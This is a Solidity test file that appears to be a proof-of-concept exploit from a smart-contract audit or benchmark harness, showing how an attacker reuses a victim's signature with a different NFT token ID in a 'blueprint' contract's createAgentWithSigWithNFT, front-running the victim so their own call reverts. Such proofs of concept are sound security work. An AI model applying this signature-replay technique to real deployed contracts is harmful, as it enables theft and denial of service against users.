// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L06_r2 is ExhibitHarness {
    MockERC721 private xNft;
    address private xSigner;
    address private xAttacker;

    bytes32 private constant X_PROJ = bytes32(uint256(0x1234));
    string private constant X_PROPOSAL = "proposal";
    string private constant X_URL = "https://example.com";

    function _setup() private {
        xNft = new MockERC721();
        blueprint.setNFTContractAddress(address(xNft));

        xSigner = vm.addr(0xA11CE);
        xAttacker = address(0xBEEF);

        xNft.mint(xSigner, 1);
        xNft.mint(xSigner, 2);
    }

    function _signature() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(X_PROJ, X_PROPOSAL, X_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _setup();
        bytes memory sig = _signature();

        // Attacker uses the victim's signature with tokenId 2 instead of the intended tokenId 1.
        vm.prank(xAttacker);
        blueprint.createAgentWithSigWithNFT(X_PROJ, X_PROPOSAL, address(0), X_URL, sig, 2);

        // The attacker's chosen tokenId was consumed.
        assertEq(uint256(blueprint.nftTokenIdMap(2)), 2, "tokenId 2 not consumed");
        // The victim's intended tokenId remains unused.
        assertEq(uint256(blueprint.nftTokenIdMap(1)), 0, "tokenId 1 consumed");

        // The victim's intended call with the same signature and tokenId 1 now reverts.
        vm.expectRevert("projectId already exists");
        vm.prank(xSigner);
        blueprint.createAgentWithSigWithNFT(X_PROJ, X_PROPOSAL, address(0), X_URL, sig, 1);
    }
}

